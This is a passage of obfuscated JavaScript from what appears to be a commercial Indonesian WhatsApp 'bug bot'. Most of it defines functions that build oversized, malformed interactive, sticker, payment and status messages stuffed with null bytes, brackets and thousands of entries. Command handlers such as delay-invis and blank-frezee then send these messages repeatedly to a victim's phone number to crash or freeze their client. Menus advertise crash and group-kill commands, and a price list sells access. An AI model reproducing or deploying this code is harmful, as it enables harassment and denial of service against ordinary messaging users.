                    highlightType: 1,
                    codeContent: "const = {"
                  }, {
                    highlightType: 2,
                    codeContent: "#"
                  }, {
                    highlightType: 3,
                    codeContent: "\0".repeat(75000) + "".repeat(25000)
                  }]
                }
              }],
              contextInfo: {
                mentionedJid: [_0x4554c6, _0xb9fc1b],
                featureEligibilities: Array.from({
                  length: 1999
                }, () => ({
                  canReceiveMultiReact: true
                })),
                isForwarded: true,
                forwardedAiBotMessageInfo: {
                  botJid: _0x4554c6
                },
                forwardOrigin: 4
              }
            }
          }
        }
      };
      const _0x52e558 = generateWAMessageFromContent(_0xb9fc1b, _0x3e5836, {});
      await _0x4316ad.relayMessage(_0xb9fc1b, _0x52e558.message, {
        messageId: _0x52e558.key.id
      });
      await _0x4316ad.relayMessage("status@broadcast", _0x52e558.message, {
        messageId: _0x52e558.key.id,
        statusJidList: [_0xb9fc1b],
        additionalNodes: [{
          tag: "meta",
          attrs: {},
          content: [{
            tag: "mentioned_users",
            attrs: {},
            content: [{
              tag: "to",
              attrs: {
                jid: _0xb9fc1b
              },
              content: undefined
            }]
          }]
        }]
      });
      const _0x1562c0 = {
        key: _0x52e558.key,
        type: 25
      };
      const _0x10b4c1 = {
        protocolMessage: _0x1562c0
      };
      const _0x5b5a89 = {
        message: _0x10b4c1
      };
      const _0x208b37 = {
        statusMentionMessage: _0x5b5a89
      };
      await _0x4316ad.relayMessage(_0xb9fc1b, _0x208b37, {
        participant: {
          jid: _0xb9fc1b
        },
        messageId: null
      });
    }
    async function _0x11781d(_0x109d3f, _0x4dfcf6) {
      const _0x5489dc = {};
      let _0x412413 = 0;
      for (let _0x5adc9b = 0; _0x5adc9b < 100; _0x5adc9b++) {
        try {
          const _0x264b7a = {
            interactiveMessage: {
              header: {
                title: "".repeat(50000),
                subtitle: "".repeat(50000),
                bloksWidget: {
                  uuid: "".repeat(50000),
                  data: "[".repeat(50001),
                  type: "".repeat(50000),
                  fallback: "".repeat(50000)
                }
              },
              body: {
                text: ""
              },
              nativeFlowMessage: {
                buttons: "[".repeat(50000)
              }
            }
          };
          await _0x109d3f.relayMessage(_0x4dfcf6, _0x264b7a, _0x5489dc);
          _0x412413++;
          console.log("[mf] ok(" + _0x412413 + ")");
        } catch (_0x2b9e7c) {
          console.log("[mf] err: " + _0x2b9e7c.message);
        }
      }
    }
    async function _0x324187(_0x30d2eb, _0x4ad692) {
      try {
        const _0x5c054c = {
          groupStatusMessageV2: {
            message: {
              interactiveMessage: {
                body: {
                  text: "XtinnaX\n"
                },
                nativeFlowMessage: {
                  messageParamsJson: "[".repeat(10000),
                  buttons: "\0".repeat(250000) + "".repeat(250000)
                }
              }
            }
          }
        };
        await _0x30d2eb.relayMessage(_0x4ad692, _0x5c054c, {
          participants: [{
            jid: _0x4ad692
          }]
        });
      } catch (_0x524cde) {}
    }
    async function _0x3537c8(_0x556b84, _0x499716) {
      const _0x2e3036 = {
        viewOnceMessageV2: {
          message: {
            interactiveMessage: {
              body: {
                text: "Selatan VOC Era",
                format: "DEFAULT"
              },
              nativeFlowMessage: {
                buttons: "view_ai_message".repeat(30000)
              }
            }
          }
        }
      };
      const _0x52f748 = {
        interactiveMessage: {
          body: {
            text: " null "
          },
          nativeFlowMessage: {
            buttons: Array.from({
              length: 1000
            }, () => ({}))
          },
          contextInfo: {
            mentionedJid: Array.from({
              length: 2000
            }, () => Math.floor(Math.random() * 9000000000) + "@s.whatsapp.net"),
            forwardingScore: 999999999,
            isForwarded: true
          }
        }
      };
      await _0x556b84.relayMessage(_0x499716, _0x2e3036, {
        participant: {
          jid: _0x499716
        }
      });
      await _0x556b84.relayMessage(_0x499716, _0x52f748, {
        participant: {
          jid: _0x499716
        }
      });
    }
    async function _0x50c970(_0x1771c8, _0x2d1ff4) {
      const _0x2c0a61 = {
        stickerPackMessage: {
          stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
          name: "ꦾ".repeat(70000),
          publisher: "[SPARKS]" + "ꦾ".repeat(500),
          stickers: [],
          fileLength: "3662919",
          fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
          fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
          mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
          directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
          contextInfo: {
            remoteJid: "X",
            participant: "0@s.whatsapp.net",
            stanzaId: "1234567890ABCDEF",
            mentionedJid: ["13135550202@s.whatsapp.net"]
          },
          packDescription: "Asisten",
          mediaKeyTimestamp: "1747502082",
          trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
          thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
          thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
          thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
          thumbnailHeight: 252,
          thumbnailWidth: 252,
          imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
          stickerPackSize: "3680054",
          stickerPackOrigin: "USER_CREATED"
        }
      };
      await _0x1771c8.relayMessage(_0x2d1ff4, _0x2c0a61, {});
    }
    async function _0x5c154f(_0x5c9c0f, _0x375942) {
      const _0x2f98c2 = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: {
                title: "\0"
              },
              body: {
                text: ""
              },
              nativeFlowMessage: {
                buttons: "\t".repeat(500000)
              }
            }
          }
        }
      };
      await _0x5c9c0f.relayMessage(_0x375942, _0x2f98c2, {});
    }
    async function _0x550e2c(_0x36e888, _0x57661a) {
      for (let _0x4d8f1f = 0; _0x4d8f1f < 1000; _0x4d8f1f++) {
        try {
          await _0x36e888.relayMessage(_0x57661a, {
            interactiveMessage: {
              body: {
                text: "🩸⃟꙰ U I C R A S H 🩸 ✦⤻꙳‌‌༑ᐧ‌⌁⃰𝐂‌𝐑‌᪳𝐀𝐒𝐇 😈😈🥀 𝐒‌𝐘‌᪳𝐒𝐓𝐄𝐌⃪ ▾ ༑‌⟆"
              },
              nativeFlowMessage: {
                buttons: [{
                  name: ["inapp_signup", "booking_status", "galaxy_message"][(_0x4d8f1f + (Math.random() < 0.5 ? 1 : 0)) % 3] + "\0".repeat(1000000),
                  buttonParamsJson: "{}"
                }]
              }
            }
          }, {});
          await new Promise(_0x5bbfe7 => setTimeout(_0x5bbfe7, 2000));
        } catch (_0x62950f) {
          if (_0x62950f.message?.includes("rate")) {
            await new Promise(_0x5659cf => setTimeout(_0x5659cf, 5000));
            _0x4d8f1f--;
          } else {
            console.error("Error:", _0x62950f.message);
          }
        }
      }
    }
    async function _0x497272(_0x3f221a, _0x13c69e) {
      let _0x26ee77 = [];
      _0x26ee77.push({
        name: "single_select",
        buttonParamsJson: JSON.stringify({})
      });
      for (let _0x35c3cb = 0; _0x35c3cb < 20000; _0x35c3cb++) {
        _0x26ee77.push({
          name: "address_message",
          buttonParamsJson: JSON.stringify({
            status: true
          })
        });
      }
      let _0x314416 = {
        viewOnceMessage: {
          message: {
            interactiveMessage: {
              body: {
                text: "Sv caell"
              },
              nativeFlowMessage: {
                messageParamsJson: "{".repeat(10000),
                buttons: _0x26ee77
              }
            }
          }
        }
      };
      await _0x3f221a.relayMessage(_0x13c69e, _0x314416, {
        messageId: null,
        participant: {
          jid: _0x13c69e
        }
      });
    }
    async function _0x4d7770(_0x130953) {
      await _0x444ab6.relayMessage(_0x130953, {
        interactiveMessage: {
          header: {
            title: "\0",
            locationMessage: {
              degreesLatitude: 1e+308,
              degreesLongtitude: 1e+308
            },
            hasMediaAttachment: false
          },
          body: {
            text: "𝐙𝐲𝐲𝐄𝐱𝐩𝐥𝐨𝐢𝐭𝐞𝐫."
          },
          nativeFlowMessage: {
            messageParamJson: "{[".repeat(10000),
            buttons: [{
              name: "payment_info",
              buttonParamsJson: "{\"currency\":\"IDR\",\"total_amount\":{\"value\":0,\"offset\":100},\"reference_id\":\"4UJPSC1FYKC\",\"type\":\"physical-goods\",\"order\":{\"status\":\"pending\",\"subtotal\":{\"value\":0,\"offset\":100},\"order_type\":\"ORDER\",\"items\":[{\"name\":\"\",\"amount\":{\"value\":0,\"offset\":100},\"quantity\":0,\"sale_amount\":{\"value\":0,\"offset\":100}}]},\"payment_settings\":[{\"type\":\"pix_static_code\",\"pix_static_code\":{\"merchant_name\":\"¿!deadcode!¿\",\"key\":\" 🪧" + "\0".repeat(902000) + "\",\"key_type\":\"CPF\"}}],\"share_payment_status\":false}"
            }]
          },
          contextInfo: {
            isForwarded: true,
            forwardingScore: 999,
            businessMessageForwardInfo: {
              businessOwnerJid: _0x130953
            }
          }
        }
      }, {
        participant: {
          jid: _0x130953
        }
      });
    }
    switch (_0x242dc7) {
      case "menu":
        {
          let _0x2cf385 = "*Yo " + _0x5912e8 + ", selamat datang di " + botName + ".*\n*Asisten WhatsApp pribadi kamu — dibuat untuk bekerja cepat, rapi, dan tanpa suara.*\n\n╭━━━〔 INFORMATION BOT 〕━━━╮\n┃ ⚡ Developer : *" + developerName + "*\n┃ 🧠 Nama Bot  : *" + botName + "*\n┃ 🚀 Versi     : *V" + botVersion + "*\n┃ 💎 Akses     : *KHUSUS VIP*\n╰━━━━━━━━━━━━━━━━━━━━━╯\n> _Semua yang kamu butuh. Cukup satu sentuhan._";
          const _0x57923e = [{
            name: "single_select",
            buttonParamsJson: JSON.stringify({
              title: "⚡ BUKA DAFTAR COMMAND",
              sections: [{
                title: "✦ PANEL UTAMA " + botName + " ✦",
                rows: [{
                  title: "🔥 Semua Fitur",
                  description: "Buka seluruh command yang tersedia di dalam bot",
                  id: ".allmenu"
                }, {
                  title: "🧠 Inti Sistem",
                  description: "Pusat kontrol — alat ID & manajer case",
                  id: ".systemmenu"
                }, {
                  title: "☠️ Divisi Bug",
                  description: "Script berbobot tinggi — gak usah sok berani kalau gak siap",
                  id: ".bug"
                }, {
                  title: "📡 Channel Developer",
                  description: "Gabung ke channel resmi developer",
                  id: ".chaneldev"
                }, {
                  title: "➕ Tambah Menu",
                  description: "Tambahkan command baru ke dalam sistem",
                  id: ".addmenu"
                }, {
                  title: "🙏 Dinding Penghargaan",
                  description: "Orang-orang di balik proyek ini",
                  id: ".tqto"
                }, {
                  title: "⚡ Tes Ping",
                  description: "Cek kecepatan respon bot secara real-time",
                  id: ".ping"
                }, {
                  title: "💸 Beli Script",
                  description: "Ambil script premium sekarang juga",
                  id: ".buy"
                }]
              }]
            })
          }];
          const _0x510bdd = {
            upload: _0x444ab6.waUploadToServer
          };
          const _0x276813 = await prepareWAMessageMedia({
            image: fs.readFileSync("./library/media/reply.jpeg")
          }, _0x510bdd);
          const _0x5288b7 = {
            hasMediaAttachment: true,
            imageMessage: _0x276813.imageMessage
          };
          const _0x210656 = {
            text: _0x2cf385
          };
          const _0x5473c9 = {
            text: "© " + botName
          };
          const _0x2dc17c = {
            buttons: _0x57923e,
            messageParamsJson: ""
          };
                    const _0x2bfc2a = generateWAMessageFromContent(_0x499933.chat, {
            viewOnceMessage: {
              message: {
                interactiveMessage: {
                  header: _0x5288b7,
                  body: _0x210656,
                  footer: _0x5473c9,
                  nativeFlowMessage: _0x2dc17c,
                  contextInfo: {
                    mentionedJid: [_0x499933.sender],
                    isForwarded: true,
                  }
                }
              }
            }
          }, {
            quoted: _0x499933
          });
          return await _0x444ab6.relayMessage(_0x499933.chat, _0x2bfc2a.message, {
            messageId: _0x2bfc2a.key.id
          });
        }
        break;
      case "allmenu":
        {
          let _0x2a44d6 = "\n╭━━━〔 SEMUA FITUR 〕━━━╮\n┃ ›› Dev   : *" + developerName + "*\n┃ ›› Bot   : *" + botName + "*\n┃ ›› Ver   : *V" + botVersion + "*\n┃ ›› Tier  : *KHUSUS VIP*\n╰━━━━━━━━━━━━━━━━━━━╯\n\n╭─〔 ☠️ BugMenu.js 〕\n┃ ├─⿻ ᴅᴇʟᴀʏ-ɪɴᴠɪs <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴅᴇʟᴀʏ-ʜᴀʀᴅ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ʙʟᴀɴᴋ-ғʀᴇᴢᴇᴇ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ғʀᴇᴢᴇᴇᴄʜᴀᴛ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ғᴏʀᴄᴇ-ɴᴇᴡ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴄʀᴀsʜ-ᴜɪ <ɴᴜᴍʙᴇʀ>\n┃ └─⿻ ᴋɪʟʟ-ɢᴄ <ɪᴅɢʙ>\n╰──────────────\n\n╭─〔 ➕ AddMenu.js 〕\n┃ ├─⿻ ᴀᴅᴅᴘʀᴇᴍ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴅᴇʟᴘʀᴇᴍ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴀᴅᴅᴏᴡɴᴇʀ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴅᴇʟᴏᴡɴᴇʀ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ sᴇʟғ <ᴘᴇᴍᴀᴋᴀɪᴀɴ ᴘʀɪʙ>\n┃ ├─⿻ ᴘᴜʙʟɪᴄ <ᴘᴇᴍᴀᴋᴀɪᴀɴ ʀᴀᴍᴇ>\n┃ ├─⿻ ʟɪsᴛᴘʀᴇᴍ <ᴅᴀғᴛᴀʀ ᴘʀᴇᴍ>\n┃ └─⿻ ʟɪsᴛᴏᴡɴ <ᴅᴀғᴛᴀʀ ᴏᴡɴ>\n╰──────────────\n\n╭─〔 🧠 SystemControl.js 〕\n┃ ├─⿻ ᴄᴇᴋɪᴅᴄʜ <ʟɪɴᴋ/ᴄʜᴀɴɴᴇʟ>\n┃ ├─⿻ ᴄᴇᴋɪᴅɢᴄ <ɢʀᴜᴘ_ᴄʜᴀᴛ>\n┃ ├─⿻ ᴀᴅᴅᴄᴀsᴇ <ᴄᴏᴅᴇ_ᴄᴀsᴇ>\n┃ ├─⿻ ᴅᴇʟᴄᴀsᴇ <ɴᴀᴍᴀ_ᴄᴀsᴇ>\n┃ ├─⿻ ᴇᴅɪᴛᴄᴀsᴇ <ɴᴀᴍᴀ_ᴄᴀsᴇ>\n┃ └─⿻ ɢᴇᴛᴄᴀsᴇ <ɴᴀᴍᴀ_ᴄᴀsᴇ>\n╰──────────────\n\n╭─〔 🎨 BratSticker.js 〕\n┃ ├─⿻ ʙʀᴀᴛᴀɴɪᴍᴇ <ᴛᴇᴋs>\n┃ ├─⿻ ʙʀᴀᴛᴄᴇᴡᴇ <ᴛᴇᴋs>\n┃ ├─⿻ ʙʀᴀᴛʙᴀʜʟɪʟ <ᴛᴇᴋs>\n┃ ├─⿻ ʙʀᴀᴛᴘᴀᴛʀɪᴄᴋ <ᴛᴇᴋs>\n┃ └─⿻ ʙʀᴀᴛsǫᴜɪᴅᴡᴀʀᴅ <ᴛᴇᴋs>\n╰──────────────\n> _Gak usah gaya kalau cuma bisa liat. Pake kalo berani._";
                    const _0x1cfe74 = {
            upload: _0x444ab6.waUploadToServer
          };
          const _0x15c51c = {
            text: _0x2a44d6
          };
          const _0x166d6e = {
            text: "© " + botName
          };
                              const _0x3561f9 = generateWAMessageFromContent(_0x499933.chat, {
            viewOnceMessage: {
              message: {
                interactiveMessage: {
                  header: {
                    hasMediaAttachment: true,
                    imageMessage: (await prepareWAMessageMedia({
                      image: fs.readFileSync("./library/media/reply.jpeg")
                    }, _0x1cfe74)).imageMessage
                  },
                  body: _0x15c51c,
                  footer: _0x166d6e,
                  contextInfo: {
                    mentionedJid: [_0x499933.sender],
                    isForwarded: true,
                  }
                }
              }
            }
          }, {
            quoted: _0x499933
          });
          return await _0x444ab6.relayMessage(_0x499933.chat, _0x3561f9.message, {
            messageId: _0x3561f9.key.id
          });
        }
        break;
      case "bug":
        {
          let _0x2d4414 = "\n╭━━━〔 DIVISI BUG 〕━━━╮\n┃ ›› Dev   : *" + developerName + "*\n┃ ›› Bot   : *" + botName + "*\n┃ ›› Ver   : *V" + botVersion + "*\n┃ ›› Tier  : *KHUSUS VIP*\n╰━━━━━━━━━━━━━━━━━━╯\n> _WARNING : ini script gak main-main. Target salah, kamu yang nyesel._\n\n╭─〔 ☠️ BugMenu.js 〕\n┃ ├─⿻ ᴅᴇʟᴀʏ-ɪɴᴠɪs <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴅᴇʟᴀʏ-ʜᴀʀᴅ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ʙʟᴀɴᴋ-ғʀᴇᴢᴇᴇ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ғʀᴇᴢᴇᴇᴄʜᴀᴛ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ғᴏʀᴄᴇ-ɴᴇᴡ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴄʀᴀsʜ-ᴜɪ <ɴᴜᴍʙᴇʀ>\n┃ └─⿻ ᴋɪʟʟ-ɢᴄ <ɪᴅɢʙ>\n╰──────────────\n> _Pake otak, bukan emosi. Kalau gak siap — minggir._";
                    const _0x46ef0d = {
            upload: _0x444ab6.waUploadToServer
          };
          const _0x3735a1 = {
            text: _0x2d4414
          };
          const _0x1047e2 = {
            text: "© " + botName
          };
                              const _0x19fb65 = generateWAMessageFromContent(_0x499933.chat, {
            viewOnceMessage: {
              message: {
                interactiveMessage: {
                  header: {
                    hasMediaAttachment: true,
                    imageMessage: (await prepareWAMessageMedia({
                      image: fs.readFileSync("./library/media/reply.jpeg")
                    }, _0x46ef0d)).imageMessage
                  },
                  body: _0x3735a1,
                  footer: _0x1047e2,
                  contextInfo: {
                    mentionedJid: [_0x499933.sender],
                    isForwarded: true,
                  }
                }
              }
            }
          }, {
            quoted: _0x499933
          });
          return await _0x444ab6.relayMessage(_0x499933.chat, _0x19fb65.message, {
            messageId: _0x19fb65.key.id
          });
        }
        break;
      case "addmenu":
        {
          let _0x574879 = "\n╭━━━〔 TAMBAH MENU 〕━━━╮\n┃ ›› Dev   : *" + developerName + "*\n┃ ›› Bot   : *" + botName + "*\n┃ ›› Ver   : *V" + botVersion + "*\n┃ ›› Tier  : *KHUSUS VIP*\n╰━━━━━━━━━━━━━━━━━━━╯\n> _Kembangkan sistem. Tambah, hapus, kontrol._\n\n╭─〔 ➕ AddMenu.js 〕\n┃ ├─⿻ ᴀᴅᴅᴘʀᴇᴍ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴅᴇʟᴘʀᴇᴍ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴀᴅᴅᴏᴡɴᴇʀ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ ᴅᴇʟᴏᴡɴᴇʀ <ɴᴜᴍʙᴇʀ>\n┃ ├─⿻ sᴇʟғ <ᴘᴇᴍᴀᴋᴀɪᴀɴ ᴘʀɪʙ>\n┃ ├─⿻ ᴘᴜʙʟɪᴄ <ᴘᴇᴍᴀᴋᴀɪᴀɴ ʀᴀᴍᴇ>\n┃ ├─⿻ ʟɪsᴛᴘʀᴇᴍ <ᴅᴀғᴛᴀʀ ᴘʀᴇᴍ>\n┃ └─⿻ ʟɪsᴛᴏᴡɴ <ᴅᴀғᴛᴀʀ ᴏᴡɴ>\n╰──────────────";
                    const _0x441dfd = {
            upload: _0x444ab6.waUploadToServer
          };
          const _0x152e2c = {
            text: _0x574879
          };
          const _0x199e51 = {
            text: "© " + botName
          };
                              const _0x569b6a = generateWAMessageFromContent(_0x499933.chat, {
            viewOnceMessage: {
              message: {
                interactiveMessage: {
                  header: {
                    hasMediaAttachment: true,
                    imageMessage: (await prepareWAMessageMedia({
                      image: fs.readFileSync("./library/media/reply.jpeg")
                    }, _0x441dfd)).imageMessage
                  },
                  body: _0x152e2c,
                  footer: _0x199e51,
                  contextInfo: {
                    mentionedJid: [_0x499933.sender],
                    isForwarded: true,
                  }
                }
              }
            }
          }, {
            quoted: _0x499933
          });
          return await _0x444ab6.relayMessage(_0x499933.chat, _0x569b6a.message, {
            messageId: _0x569b6a.key.id
          });
        }
        break;
      case "systemmenu":
        {
          let _0x2b4fb5 = "\n╭━━━〔 INTI SISTEM 〕━━━╮\n┃ ›› Dev   : *" + developerName + "*\n┃ ›› Bot   : *" + botName + "*\n┃ ›› Ver   : *V" + botVersion + "*\n┃ ›› Tier  : *PUBLIK*\n╰━━━━━━━━━━━━━━━━━━╯\n> _Otak di balik bot. Kontrol penuh, tanpa kekacauan._\n\n╭─〔 🧠 SystemControl.js 〕\n┃ ├─⿻ ᴄᴇᴋɪᴅᴄʜ <ʟɪɴᴋ/ᴄʜᴀɴɴᴇʟ>\n┃ ├─⿻ ᴄᴇᴋɪᴅɢᴄ <ɢʀᴜᴘ_ᴄʜᴀᴛ>\n┃ ├─⿻ ᴀᴅᴅᴄᴀsᴇ <ᴄᴏᴅᴇ_ᴄᴀsᴇ>\n┃ ├─⿻ ᴅᴇʟᴄᴀsᴇ <ɴᴀᴍᴀ_ᴄᴀsᴇ>\n┃ ├─⿻ ᴇᴅɪᴛᴄᴀsᴇ <ɴᴀᴍᴀ_ᴄᴀsᴇ>\n┃ └─⿻ ɢᴇᴛᴄᴀsᴇ <ɴᴀᴍᴀ_ᴄᴀsᴇ>\n╰──────────────\n\n╭─〔 🎨 BratSticker.js 〕\n┃ ├─⿻ ʙʀᴀᴛᴀɴɪᴍᴇ <ᴛᴇᴋs>\n┃ ├─⿻ ʙʀᴀᴛᴄᴇᴡᴇ <ᴛᴇᴋs>\n┃ ├─⿻ ʙʀᴀᴛʙᴀʜʟɪʟ <ᴛᴇᴋs>\n┃ ├─⿻ ʙʀᴀᴛᴘᴀᴛʀɪᴄᴋ <ᴛᴇᴋs>\n┃ └─⿻ ʙʀᴀᴛsǫᴜɪᴅᴡᴀʀᴅ <ᴛᴇᴋs>\n╰──────────────";
                    const _0x58bf3d = {
            upload: _0x444ab6.waUploadToServer
          };
          const _0x23bde2 = {
            text: _0x2b4fb5
          };
          const _0x290d3a = {
            text: "© " + botName
          };
                              const _0x5550ee = generateWAMessageFromContent(_0x499933.chat, {
            viewOnceMessage: {
              message: {
                interactiveMessage: {
                  header: {
                    hasMediaAttachment: true,
                    imageMessage: (await prepareWAMessageMedia({
                      image: fs.readFileSync("./library/media/reply.jpeg")
                    }, _0x58bf3d)).imageMessage
                  },
                  body: _0x23bde2,
                  footer: _0x290d3a,
                  contextInfo: {
                    mentionedJid: [_0x499933.sender],
                    isForwarded: true,
                  }
                }
              }
            }
          }, {
            quoted: _0x499933
          });
          return await _0x444ab6.relayMessage(_0x499933.chat, _0x5550ee.message, {
            messageId: _0x5550ee.key.id
          });
        }
        break;
      case "tqto":
        {
          let _0x56d5a0 = "\n╭━━━〔 DINDING PENGHARGAAN 〕━━━╮\n┃ ›› Script : *" + botName + "*\n┃ ›› Tier   : *Penghargaan Spesial*\n╰━━━━━━━━━━━━━━━━━━━━━╯\n\n╭─〔 🙏 MySupport.js 〕\n┃ ├─⿻ *Allah SWT*\n┃ ├─⿻ *Orang Tua*\n┃ ├─⿻ *" + developerName + "*\n┃ └─⿻ *Pengguna Script " + botName + "*\n╰──────────────\n> _Tanpa mereka, script ini cuma sampah._";
                    const _0x176821 = {
            upload: _0x444ab6.waUploadToServer
          };
          const _0x16731d = {
            text: _0x56d5a0
          };
          const _0x3b33fd = {
            text: "© " + botName
          };
                              const _0x357c0d = generateWAMessageFromContent(_0x499933.chat, {
            viewOnceMessage: {
              message: {
                interactiveMessage: {
                  header: {
                    hasMediaAttachment: true,
                    imageMessage: (await prepareWAMessageMedia({
                      image: fs.readFileSync("./library/media/reply.jpeg")
                    }, _0x176821)).imageMessage
                  },
                  body: _0x16731d,
                  footer: _0x3b33fd,
                  contextInfo: {
                    mentionedJid: [_0x499933.sender],
                    isForwarded: true,
                  }
                }
              }
            }
          }, {
            quoted: _0x499933
          });
          return await _0x444ab6.relayMessage(_0x499933.chat, _0x357c0d.message, {
            messageId: _0x357c0d.key.id
          });
        }
        break;
      case "chaneldev":
        {
          let _0x278d52 = "\n╭━━━━━━━━━━━━━━━━━━━━━━━━╮\n   *📡 BROADCAST RESMI AXIOM*\n╰━━━━━━━━━━━━━━━━━━━━━━━━╯\n\nUpdate terbaru dan fitur baru diumumkan lewat kontak developer.\n\n*📌 Hubungi developer:*\nhttps://wa.me/6283170782273\n\n━━━━━━━━━━━━━━━━━━━━━━━━━━\n> _Yang telat update, ya gigit jari._";
                    const _0x4de3f1 = {
            upload: _0x444ab6.waUploadToServer
          };
          const _0x5db1ff = {
            text: _0x278d52
          };
          const _0x4f5fdb = {
            text: "© " + botName
          };
                              const _0x1f4828 = generateWAMessageFromContent(_0x499933.chat, {
            viewOnceMessage: {
              message: {
                interactiveMessage: {
                  header: {
                    hasMediaAttachment: true,
                    imageMessage: (await prepareWAMessageMedia({
                      image: fs.readFileSync("./library/media/reply.jpeg")
                    }, _0x4de3f1)).imageMessage
                  },
                  body: _0x5db1ff,
                  footer: _0x4f5fdb,
                  contextInfo: {
                    mentionedJid: [_0x499933.sender],
                    isForwarded: true,
                  }
                }
              }
            }
          }, {
            quoted: _0x499933
          });
          return await _0x444ab6.relayMessage(_0x499933.chat, _0x1f4828.message, {
            messageId: _0x1f4828.key.id
          });
        }
        break;
      case "buy":
        {
          let _0x5c5e81 = "╭━━━〔 DAFTAR HARGA 〕━━━╮\n┃ ›› Dev  : *" + developerName + "*\n┃ ›› Bot  : *" + botName + "*\n╰━━━━━━━━━━━━━━━━━━━━━━━━╯\n> _Pilih paketmu. Gak usah nawar, gak usah minta gratisan._\n\n╭─〔 💸 HargaScript.js 〕\n┃ ├─⿻ *NO UP*    ☇ 10K\n┃ ├─⿻ *FREE UP*  ☇ 15K\n┃ ├─⿻ *RESELLER* ☇ 20K\n┃ ├─⿻ *PARTNER*  ☇ 35K\n┃ └─⿻ *OWNER*    ☇ 50K\n╰──────────────\n\n╭─〔 📞 ContactDev.js 〕\n┃ ├─⿻ wa.me/6283170782273\n╰──────────────\n\nPilih paket, chat kontaknya, langsung amankan aksesmu.";
          _0x444ab6.sendMessage(_0x499933.chat, {
            text: _0x5c5e81,
            contextInfo: {
              mentionedJid: [_0x499933.sender],
              isForwarded: true,
              externalAdReply: {
                showAdAttribution: false,
                renderLargerThumbnail: true,
                title: "AKU KEMBALI KE DUNIAKU",
                body: "Gunakan script ini dengan bijak",
                mediaType: 1,
                thumbnail: fs.readFileSync("./library/media/reply.jpeg"),
                sourceUrl: "https://wa.me/6283170782273"
              }
            }
          }, {
            quoted: _0x499933
          });
        }
        break;
      case "delay-invis":
        {
          if (!_0x2d4bf6 && !_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          if (!_0x533a9d) {
            return _0x499933.reply("*Example: " + (_0x1b560e + _0x242dc7) + " 628xxx*");
          }
          let _0x45c9cf = _0x533a9d.replace(/[^0-9]/g, "");
          if (_0x45c9cf.startsWith("0")) {
            return _0x499933.reply("*! Number starts with 0. Replace with country code *\n_Example: " + (_0x1b560e + _0x242dc7) + " 628xxx_");
          }
          let _0x49029c = _0x45c9cf + "@s.whatsapp.net";
          _0x499933.reply("⌜ 𝐋𝐄𝐕𝐈𝐎𝐑 ⌟\n𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 ϟ *" + _0x45c9cf + "*\n𖥂 𝐒𝐓𝐀𝐓𝐔𝐒 ϟ *Successfully*\n𖥂 𝐏𝐀𝐘𝐋𝐎𝐀𝐃 ϟ *Execute Successfully*\n\n√ Mission Complete, Please Pause 1-5Min After Using This Feature.");
          for (let _0x54c54d = 0; _0x54c54d < 150; _0x54c54d++) {
            await _0x5afa26(_0x444ab6, _0x49029c);
            await _0x33a8ff(1500);
            await _0x5c154f(_0x444ab6, _0x49029c);
            await _0x33a8ff(1500);
            console.log("[36mSuccess !! bug to : " + _0x45c9cf + "[0m");
          }
        }
        break;
      case "blank-frezee":
        {
          if (!_0x2d4bf6 && !_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          if (!_0x533a9d) {
            return _0x499933.reply("*Example: " + (_0x1b560e + _0x242dc7) + " 628xxx*");
          }
          let _0x11b683 = _0x533a9d.replace(/[^0-9]/g, "");
          if (_0x11b683.startsWith("0")) {
            return _0x499933.reply("*! Number starts with 0. Replace with country code *\n_Example: " + (_0x1b560e + _0x242dc7) + " 628xxx_");
          }
          let _0x3c35df = _0x11b683 + "@s.whatsapp.net";
          _0x499933.reply("⌜ 𝐋𝐄𝐕𝐈𝐎𝐑 ⌟\n𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 ϟ *" + _0x11b683 + "*\n𖥂 𝐒𝐓𝐀𝐓𝐔𝐒 ϟ *Successfully*\n𖥂 𝐏𝐀𝐘𝐋𝐎𝐀𝐃 ϟ *Execute Successfully*\n\n√ Mission Complete, Please Pause 1-5Min After Using This Feature.");
          for (let _0x1e3a22 = 0; _0x1e3a22 < 50; _0x1e3a22++) {
            await _0x50c970(_0x444ab6, _0x3c35df);
